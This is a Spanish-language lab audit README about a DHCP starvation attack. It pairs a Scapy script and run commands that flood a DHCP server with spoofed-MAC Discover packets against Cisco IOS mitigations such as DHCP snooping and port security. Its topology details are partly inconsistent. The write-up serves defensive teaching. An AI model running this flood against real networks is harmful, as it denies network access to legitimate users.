# DHCP Starvation Attack

**Auditoría de Seguridad - Capa 2 y 3**

## 📋 Tabla de Contenidos

- [Descripción General](#descripción-general)
- [Topología de Red](#topología-de-red)
- [Objetivo del Ataque](#objetivo-del-ataque)
- [Lógica del Script](#lógica-del-script)
- [Requisitos Técnicos](#requisitos-técnicos)
- [Instalación y Configuración](#instalación-y-configuración)
- [Ejecución del Ataque](#ejecución-del-ataque)
- [Evidencia de Impacto](#evidencia-de-impacto)
- [Medidas de Mitigación](#medidas-de-mitigación)
- [Conclusiones](#conclusiones)

---

## Descripción General

El ataque de **DHCP Starvation** es una técnica de denegación de servicio (DoS) que agota el pool de direcciones IP disponibles del servidor DHCP, impidiendo que clientes legítimos obtengan configuración de red. Este ataque afecta la disponibilidad de servicios al nivel de Capa 2 y 3 del modelo OSI.

### Impacto en la Seguridad

| Aspecto | Descripción |
|--------|-------------|
| **Confidencialidad** | No aplica directamente |
| **Integridad** | No aplica directamente |
| **Disponibilidad** | ⚠️ **CRÍTICA** - Los hosts no pueden obtener IP |
| **Tipo de Ataque** | Denegación de Servicio (DoS) |
| **Capa OSI** | Capa 2 (Enlace) y Capa 3 (Red) |

---

## Topología de Red

```
                        ┌─────────────────┐
                        │   Router (R1)   │
                        │  192.168.11.1   │
                        └────────┬────────┘
                                 │
                    ┌────────────┼────────────┐
                    │                         │
                 (VLAN 1)                  (VLAN 1)
                    │                         │
        ┌───────────────────┐    ┌───────────────────┐
        │  Switch (S1)      │    │  Atacante (Kali)  │
        │  172.30.0.0/16    │    │   192.168.11.240  │
        └────────┬──────────┘    └───────────────────┘
                 │
    ┌────────────┼────────────────┐
    │            │                │
(Port 1)     (Port 2)         (Port 3)
    │            │                │
    │            │                │
 ┌──────────┐ ┌──────────┐   ┌──────────┐
 │ Víctima 1│ │ Víctima 2│   │ Víctima 3│
 │DHCP Pool │ │DHCP Pool │   │DHCP Pool │
 │192.168.  │ │192.168.  │   │192.168.  │
 │11.0/24   │ │11.0/24   │   │11.0/24   │
 └──────────┘ └──────────┘   └──────────┘
```

### Configuración de Dispositivos

| Dispositivo | Dirección IP | Rol | VLAN |
|-----------|-------------|-----|------|
| **Router (R1)** | 192.168.11.1 | Gateway/DHCP Server | 1 |
| **Switch (S1)** | N/A (L2) | Distribución de datos | 1 |
| **Atacante (Kali)** | 192.168.11.240 | Generador de tráfico | 1 |
| **Víctimas** | 192.168.11.0/24 (Pool) | Hosts clientes | 1 |

---

## Objetivo del Ataque

**Agotar el pool de direcciones DHCP (192.168.11.0/24)** enviando múltiples solicitudes DHCP Discover con direcciones MAC aleatorias, causando:

✓ Agotamiento del pool de direcciones IP disponibles  
✓ Denegación de servicio (DoS) para clientes legítimos  
✓ Interrupción de conectividad de red  
✓ Fuerza bruta sobre el servidor DHCP  

---

## Lógica del Script

### Funcionamiento

El script utiliza **Scapy** para:

1. **Generación de MACs Aleatorias**: Crea direcciones MAC ficticiasúnicas en cada iteración
2. **Construcción de Paquetes DHCP**: Ensambla paquetes DHCP Discover según RFC 2131
3. **Envío de Ráfagas**: Transmite múltiples paquetes en intervalos configurables
4. **Exhaustión**: Continúa hasta agotar el pool de direcciones

```python
# Pseudocódigo de la lógica principal
from scapy.all import Ether, IP, UDP, DHCP, BOOTP, RandMAC, sendp

def dhcp_starvation_attack(interface, target_gateway, num_packets=100, delay=0.1):
    """
    Ejecuta ataque DHCP Starvation
    
    Args:
        interface: Interfaz de red (ej: eth0)
        target_gateway: Gateway del servidor DHCP
        num_packets: Cantidad de solicitudes DHCP
        delay: Retardo entre paquetes
    """
    for i in range(num_packets):
        # Generar MAC aleatoria
        spoofed_mac = RandMAC()
        
        # Construir paquete DHCP Discover
        packet = Ether(dst="ff:ff:ff:ff:ff:ff", src=spoofed_mac) / \
                 IP(src="0.0.0.0", dst="255.255.255.255") / \
                 UDP(sport=68, dport=67) / \
                 BOOTP(chaddr=spoofed_mac) / \
                 DHCP(options=[("message-type", "discover"), "end"])
        
        # Enviar paquete
        sendp(packet, iface=interface, verbose=True)
        time.sleep(delay)
```

### Parámetros Configurables

```bash
# Ejemplo de ejecución
sudo python3 dhcp_starvation.py \
    --interface eth0 \
    --num-packets 254 \
    --delay 0.05 \
    --target-subnet 192.168.11.0/24
```

---

## Requisitos Técnicos

### Software

| Componente | Versión | Instalación |
|-----------|---------|-------------|
| **Python** | 3.8+ | `apt-get install python3` |
| **Scapy** | 2.4+ | `pip3 install scapy` |
| **Linux** | Ubuntu/Kali | Sistema operativo base |

### Hardware

- **Interfaz de Red**: Ethernet (mínimo 1Gbps recomendado)
- **Privilegios**: Root/sudo requerido
- **Memoria**: 512 MB mínimo

### Dependencias

```bash
# Instalación de dependencias
sudo apt-get update
sudo apt-get install -y python3 python3-pip tcpdump
pip3 install scapy
```

---

## Instalación y Configuración

### Paso 1: Clonar el Repositorio

```bash
git clone https://github.com/tu-usuario/dhcp-starvation.git
cd dhcp-starvation
```

### Paso 2: Verificar Conectividad

```bash
# Verificar interfaz de red
ip addr show

# Verificar conectividad con el gateway
ping 192.168.11.1
```

### Paso 3: Configurar IP Forwarding (si es necesario)

```bash
# En Kali Linux
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
sudo sysctl -w net.ipv4.ip_forward=1
```

### Paso 4: Instalar Dependencias

```bash
sudo pip3 install -r requirements.txt
```

**Contenido de requirements.txt:**
```
scapy==2.4.5
netaddr==0.8.0
```

---

## Ejecución del Ataque

### Verificación Previa

```bash
# 1. Verificar estado actual del pool DHCP (desde el router)
show ip dhcp binding

# 2. Capturar tráfico DHCP para baseline
sudo tcpdump -i eth0 -nn "port 67 or port 68" -c 10
```

### Ejecutar el Ataque

```bash
# Opción 1: Ejecución básica
sudo python3 dhcp_starvation.py

# Opción 2: Con parámetros personalizados
sudo python3 dhcp_starvation.py \
    --interface eth0 \
    --gateway 192.168.11.1 \
    --packets 254 \
    --delay 0.05 \
    --verbose

# Opción 3: Monitoreo en tiempo real con tcpdump
sudo tcpdump -i eth0 -nn "port 67 or port 68" &
sudo python3 dhcp_starvation.py --packets 100
```

### Detener el Ataque

```bash
# Enviar SIGINT (Ctrl+C) o usar:
pkill -f dhcp_starvation.py
```

---

## Evidencia de Impacto

### Captura de Pantalla 1: Antes del Ataque

![Estado DHCP Previo](./screenshots/R1-antes-at1.png)

*Descripción: Captura del router mostrando el pool DHCP íntegro con direcciones disponibles.*

### Captura de Pantalla 2: Durante el Ataque

![Lanzamiento del Ataque](./screenshots/lanzando-at1-starvation.png)

*Descripción: Ejecución del script de ataque DHCP Starvation con múltiples DHCP Discover.*

### Captura de Pantalla 3: Después del Ataque

![Estado DHCP Posterior](./screenshots/R1-despues-at1.png)

*Descripción: Pool DHCP completamente agotado, todas las direcciones asignadas a MACs aleatorias.*

### Captura de Pantalla 4: Análisis con Wireshark

![Análisis Wireshark](./screenshots/wireshark-dhcp-starvation.png)

*Descripción: Captura de paquetes mostrando la ráfaga de DHCP Discover con MACs variadas.*

### Métricas de Impacto

| Métrica | Valor |
|--------|-------|
| **Pool DHCP Original** | 254 direcciones (192.168.11.0/24) |
| **Direcciones Agotadas** | 254 (100%) |
| **Tiempo de Agotamiento** | ~12 segundos |
| **Clientes Afectados** | Todos los nuevos intentos DHCP |
| **Disponibilidad Servicio** | 0% (Denegación Total) |

---

## Medidas de Mitigación

### 1. Port Security en Cisco IOS

**Objetivo**: Limitar la cantidad de MACs por puerto para evitar agotamiento por MACs aleatorias.

```ios
! Configuración del Switch S1

configure terminal

! Habilitar Port Security en interfaz VLAN 1
interface Ethernet0/1
 switchport mode access
 switchport port-security
 switchport port-security maximum 5
 switchport port-security violation restrict
 switchport port-security mac-address sticky
 exit

interface Ethernet0/2
 switchport mode access
 switchport port-security
 switchport port-security maximum 5
 switchport port-security violation restrict
 switchport port-security mac-address sticky
 exit

! Puerto del Router/DHCP Server (confiable)
interface Ethernet0/0
 switchport mode access
 switchport port-security
 switchport port-security maximum 10
 switchport port-security violation protect
 exit

! Verificar configuración
end
show port-security
show port-security interface Ethernet0/1
```

### 2. DHCP Snooping (Mitigación Principal)

```ios
configure terminal

! Habilitar DHCP Snooping globalmente
ip dhcp snooping
ip dhcp snooping vlan 1

! Definir puertos confiables (Trust - donde está el servidor DHCP)
interface Ethernet0/0
 ip dhcp snooping trust
 exit

! Puertos no confiables (Untrust - donde están las víctimas)
interface Ethernet0/1
 ip dhcp snooping limit rate 10
 exit

interface Ethernet0/2
 ip dhcp snooping limit rate 10
 exit

! Opciones adicionales
ip dhcp snooping database /bootflash/dhcp_snooping.db
ip dhcp snooping information option

end

! Verificar estado
show ip dhcp snooping
show ip dhcp snooping binding
```

### 3. DAI (Dynamic ARP Inspection)

```ios
configure terminal

! Habilitar DAI en VLAN 1
ip arp inspection vlan 1

! Definir puertos confiables
interface Ethernet0/0
 ip arp inspection trust
 exit

! Puertos de validación
interface Ethernet0/1
 ip arp inspection validate src-mac dst-mac ip
 exit

end

! Verificar
show ip arp inspection vlan 1
```

### 4. Rate Limiting DHCP en Router

```ios
configure terminal

! Aplicar rate-limiting en interfaz DHCP
interface Vlan 1
 description LAN
 ip address 192.168.11.1 255.255.255.0
 ip dhcp server
 exit

! Limitar tasa de peticiones DHCP
ip access-list extended DHCP_LIMIT
 permit udp any any eq 67
 permit udp any any eq 68
 exit

! Aplicar con QoS si es disponible
class-map DHCP_CLASS
 match access-group name DHCP_LIMIT
 exit

policy-map DHCP_RATE_LIMIT
 class DHCP_CLASS
  police 100 25000 25000 conform-action transmit exceed-action drop
 exit

interface Vlan 1
 service-policy input DHCP_RATE_LIMIT
 exit

end
```

### 5. Monitoreo y Alertas

```ios
configure terminal

! Logging de eventos DHCP
logging host 192.168.11.100
logging trap warnings
logging on

! Alertar sobre cambios en DHCP por puerto
snmp-server community public RO 1
snmp-server trap-source Vlan 1
snmp-server enable traps dhcp

end

! Verificar logs
show logging
```

### 6. Script de Validación (Bash)

```bash
#!/bin/bash
# validate_dhcp_security.sh

echo "[*] Verificando seguridad DHCP..."

# Verificar conectividad con gateway
ping -c 1 192.168.11.1 > /dev/null && echo "[+] Gateway alcanzable" || echo "[-] Gateway no responde"

# Obtener una dirección IP
timeout 5 dhclient -1 eth0 2>/dev/null

# Verificar dirección asignada
IP=$(ip addr show eth0 | grep "inet " | awk '{print $2}' | cut -d'/' -f1)
echo "[+] IP Asignada: $IP"

# Verificar gateway por defecto
GW=$(ip route show | grep default | awk '{print $3}')
echo "[+] Gateway: $GW"

# Test de conectividad
ping -c 1 192.168.11.1 > /dev/null && echo "[+] DHCP funcional" || echo "[-] DHCP comprometido"
```

---

## Conclusiones

### Hallazgos Críticos

1. ✓ **Vulnerabilidad Confirmada**: El servidor DHCP es vulnerable a ataques de agotamiento sin protecciones adicionales
2. ✓ **Impacto Crítico**: Denegación de servicio total en la red
3. ✓ **Facilidad de Ejecución**: Requiere solo acceso a la red local

### Recomendaciones

| Prioridad | Recomendación | Implementación |
|-----------|---------------|----------------|
| **CRÍTICA** | Implementar DHCP Snooping | Inmediato |
| **CRÍTICA** | Configurar Port Security | Inmediato |
| **ALTA** | Habilitar DAI | Dentro de 30 días |
| **MEDIA** | Monitoreo SNMP | Dentro de 60 días |
| **MEDIA** | Segregación de VLAN | Según arquitectura |

---

## Referencias

- [RFC 2131 - DHCP Protocol](https://tools.ietf.org/html/rfc2131)
- [Cisco DHCP Snooping Configuration](https://www.cisco.com/c/en/us/td/docs/switches/lan/catalyst3750/software/release/12-2_25_seb/configuration/guide/3750scg/swdhcp.html)
- [Scapy Documentation](https://scapy.readthedocs.io/)
- [OWASP - DHCP Attacks](https://owasp.org/www-community/attacks/DHCP_Starvation)

---

**Auditoría Realizada**: Febrero 2026  
**Estado**: Completado  
**Versión**: 1.0
